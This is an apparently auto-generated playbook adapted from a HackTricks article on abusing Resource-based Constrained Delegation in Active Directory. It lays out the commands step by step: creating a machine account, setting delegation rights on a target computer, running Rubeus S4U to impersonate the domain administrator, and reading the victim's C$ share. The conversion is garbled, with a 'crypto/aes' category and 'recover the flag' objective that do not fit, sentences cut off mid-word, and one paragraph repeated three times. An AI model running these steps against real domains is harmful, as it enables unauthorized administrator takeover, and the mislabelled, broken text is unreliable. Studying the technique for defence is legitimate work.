# Resource-based Constrained Delegation

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-BE61CF2653AB83AA`
> Repository: shishirsub10/hacktricks
> Original path: windows-hardening/active-directory-methodology/resource-based-constrained-delegation.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/active-directory-methodology/resource-based-constrained-delegation.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `aes`
**Platform:** Unknown
**Difficulty:** 

## Description

This is similar to the basic Constrained Delegation but instead of giving permissions to an object to impersonate any user against a service. Resource-based Constrain Delegation sets in the object who is able to impersonate any user against it. In this case, the constrained object will have an attribute called _msDS-AllowedToActOnBehalfOfOtherIdentity_ with the name of the user that can impersonate any other user against it. Another important difference from this Constrained Delegation to the other delegations is that any user with write permissions over a machine account (_GenericAll/GenericWrite/WriteDacl/WriteProperty/etc_) can set the _msDS-AllowedToActOnBehalfOfOtherIdentity_ (In the ot

## Concept

Back in Constrained Delegation it was told that the TrustedToAuthForDelegation flag inside the _userAccountControl_ value of the user is needed to perform a S4U2Self. But that's not completely truth.\ The reality is that even without that value, you can perform a S4U2Self against any user if you are a service (have a SPN) but, if you have TrustedToAuthForDelegation the returned TGS will be Forwardable and if you don't have that flag the returned TGS won't be Forwardable. However, if the TGS used in S4U2Proxy is NOT Forwardable trying to abuse a basic Constrain Delegation it won't work. But if you are trying to exploit a Resource-Based constrain delegation, it will work (this is not a vulnera

## Objective

Reproduce the documented solution for Resource-based Constrained Delegation and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Attack structure
- Creating a Computer Object
- Configuring R**esource-based Constrained Delegation
- Performing a complete S4U attack

## Tools

bloodhound

## Phases

### exploitation: Attack structure

If you have write equivalent privileges over a Computer account you can obtain privileged access in that machine. Suppose that the attacker has already write equivalent privileges over the victim computer. 1. The attacker compromises an account that has a SPN or creates one (“Service A”). Note that any _Admin User_ without any other special privilege can create up until 10 Computer objects (_MachineAccountQuota_) and set them a SPN. So the attacker can just create a Computer object and set a SPN

```bash
Get-DomainObject -Identity "dc=domain,dc=local" -Domain domain.local | select MachineAccountQuota
```

### analysis: Creating a Computer Object

You can create a computer object inside the domain using powermad:

```bash
import-module powermad
New-MachineAccount -MachineAccount SERVICEA -Password $(ConvertTo-SecureString '123456' -AsPlainText -Force) -Verbose

# Check if created
Get-DomainComputer SERVICEA
```

### exploitation: Configuring R**esource-based Constrained Delegation**

Using activedirectory PowerShell module Using powerview

```bash
Set-ADComputer $targetComputer -PrincipalsAllowedToDelegateToAccount SERVICEA$ #Assing delegation privileges
Get-ADComputer $targetComputer -Properties PrincipalsAllowedToDelegateToAccount #Check that it worked
```

**Expected:** $ComputerSid = Get-DomainComputer FAKECOMPUTER -Properties objectsid | Select -Expand objectsid
$SD = New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList "O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;$ComputerSid)"
$SDBytes = New-Object byte[] ($SD.BinaryLength)
$SD.GetBinaryForm($SDBytes, 0)
Get-DomainComputer $targetComputer | Set-DomainObject -Set @{'msds-allowedtoactonbehalfofotheridentity'=$SDBytes}

#Check that it worked
Get-DomainComputer $targetComputer -Properties 'msds-allowedtoactonbehalfofotheridentity'

msds-allowedtoactonbehalfofotheridentity
----------------------------------------
{1, 0, 4, 128...}

### exploitation: Performing a complete S4U attack

First of all, we created the new Computer object with the password 123456, so we need the hash of that password: This will print the RC4 and AES hashes for that account.\ Now, the attack can be performed: You can generate more tickets just asking once using the /altservice param of Rubeus: {% hint style="danger" %} Note that users has an attribute called "Cannot be delegated". If a user has this attribute to True, you won't be able to impersonate him . This property can be seen inside bloodhound

```bash
.\Rubeus.exe hash /password:<REDACTED_SECRET> /user:FAKECOMPUTER$ /domain:domain.local
```

### exploitation: Performing a complete S4U attack (command 2)

First of all, we created the new Computer object with the password 123456, so we need the hash of that password: This will print the RC4 and AES hashes for that account.\ Now, the attack can be performed: You can generate more tickets just asking once using the /altservice param of Rubeus: {% hint style="danger" %} Note that users has an attribute called "Cannot be delegated". If a user has this attribute to True, you won't be able to impersonate him . This property can be seen inside bloodhound

```bash
rubeus.exe s4u /user:FAKECOMPUTER$ /aes256: /aes128: /rc4: /impersonateuser:administrator /msdsspn:cifs/victim.domain.local /domain:domain.local /ptt
```

### exploitation: Performing a complete S4U attack (command 3)

First of all, we created the new Computer object with the password 123456, so we need the hash of that password: This will print the RC4 and AES hashes for that account.\ Now, the attack can be performed: You can generate more tickets just asking once using the /altservice param of Rubeus: {% hint style="danger" %} Note that users has an attribute called "Cannot be delegated". If a user has this attribute to True, you won't be able to impersonate him . This property can be seen inside bloodhound

```bash
rubeus.exe s4u /user:FAKECOMPUTER$ /aes256: /impersonateuser:administrator /msdsspn:cifs/victim.domain.local /altservice:krbtgt,cifs,host,http,winrm,RPCSS,wsman,ldap /domain:domain.local /ptt
```

### analysis: Accessing

The last command line will perform the complete S4U attack and will inject the TGS from Administrator to the victim host in memory.\ In this example it was requested a TGS for the CIFS service from Administrator, so you will be able to access C$:

```bash
ls \\victim.domain.local\C$
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `windows-hardening/active-directory-methodology/resource-based-constrained-delegation.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/active-directory-methodology/resource-based-constrained-delegation.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
